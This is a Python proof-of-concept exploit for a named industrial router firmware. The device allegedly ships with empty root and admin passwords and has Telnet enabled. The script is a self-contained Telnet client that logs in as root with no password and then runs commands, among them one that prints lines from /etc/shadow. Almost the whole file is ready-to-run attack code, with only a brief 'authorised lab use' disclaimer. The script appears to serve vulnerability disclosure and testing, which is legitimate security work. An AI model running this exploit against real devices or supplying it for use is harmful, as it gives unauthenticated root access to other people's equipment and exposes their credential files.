#!/usr/bin/env python3
"""PoC -- NetModule NG800, NETBIRD software 5.0.0.104 (firmware NG800_Software_Release-signed.img):
unauthenticated root login over Telnet with an EMPTY password.

The device ships with `root::...` and `admin::...` in /etc/shadow and starts `telnetd -l /bin/login`
on port 23 by default. BusyBox login does not even ask for a password when the account's password
field is empty, so typing "root" at the prompt drops into /bin/ash as uid 0.

usage:  python3 telnet_blank_login.py <host> [port=23] [user=root]
Lab use only, on devices you are authorised to test. Standard library only (no telnetlib needed).
"""
import re, select, socket, sys, time

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
ANSI = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")


class RawTelnet:
    """Minimal Telnet client: answers IAC negotiation, keeps the server text as-is."""

    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=20)
        self.text = ""            # server output, IAC removed
        self.pending = b""

    def _read(self, wait):
        r, _, _ = select.select([self.s], [], [], wait)
        if not r:
            return False
        data = self.pending + self.s.recv(65536)
        if not data:
            raise EOFError("connection closed by server")
        self.pending, out, reply, i = b"", bytearray(), bytearray(), 0
        while i < len(data):
            c = data[i]
            if c != IAC:
                out.append(c)
                i += 1
            elif i + 1 >= len(data):
                self.pending = data[i:]
                break
            elif data[i + 1] == IAC:
                out.append(IAC)
                i += 2
            elif data[i + 1] in (WILL, WONT, DO, DONT):
                if i + 2 >= len(data):
                    self.pending = data[i:]
                    break
                cmd, opt = data[i + 1], data[i + 2]
                if cmd == WILL:                       # accept ECHO(1) and SGA(3), refuse the rest
                    reply += bytes([IAC, DO if opt in (1, 3) else DONT, opt])
                elif cmd == WONT:
                    reply += bytes([IAC, DONT, opt])
                else:                                 # DO / DONT: we support no option
                    reply += bytes([IAC, WONT, opt])
                i += 3
            elif data[i + 1] == SB:
                j = data.find(bytes([IAC, SE]), i)
                if j < 0:
                    self.pending = data[i:]
                    break
                i = j + 2
            else:
                i += 2
        if reply:
            self.s.sendall(reply)
        if out:
            self.text += ANSI.sub("", bytes(out).decode("utf-8", "replace").replace("\r\n", "\n").replace("\r", "\n"))
            return True
        return False

    def expect(self, pattern, timeout):
        end = time.monotonic() + timeout
        while True:
            m = re.search(pattern, self.text)
            if m:
                return self.text[:m.start()]
            if time.monotonic() > end:
                raise TimeoutError(f"no {pattern!r} within {timeout}s; got: {self.text[-300:]!r}")
            self._read(0.3)

    def send(self, line):
        self.s.sendall(line.encode() + b"\r\n")


def main():
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 23
    user = sys.argv[3] if len(sys.argv) > 3 else "root"
    t = RawTelnet(host, port)
    banner = t.expect(r"login: ?", 30)
    print(banner + "login:", end=" ", flush=True)
    t.send(user)                                     # username only -- there is NO password to type
    print(f"<typed {user!r}>", flush=True)
    t.expect(r"(Password:?|Login incorrect|\$ |# |>)", 20)
    if "Password" in t.text[-40:]:
        t.send("")                                   # ENTER: empty password (SSH/dropbear -B path behaves the same)
        print("<pressed ENTER: empty password>", flush=True)
        t.expect(r"(\$ |# |>)", 20)
    elif "incorrect" in t.text.lower():
        sys.exit("login failed -- the account is not in the factory-default state:\n" + t.text)
    print(t.text[len(banner) + 7:], end="", flush=True)
    for cmd in ("id -u; id", "cat /etc/release-info", "head -n 2 /etc/shadow"):
        t.text = ""
        t.send(cmd)
        out = t.expect(r"(\$ |# )$", 20)
        print(out, end="", flush=True)
    t.send("exit")
    time.sleep(0.5)
    print("\n[+] done: commands above were executed by the unauthenticated Telnet session")


if __name__ == "__main__":
    main()
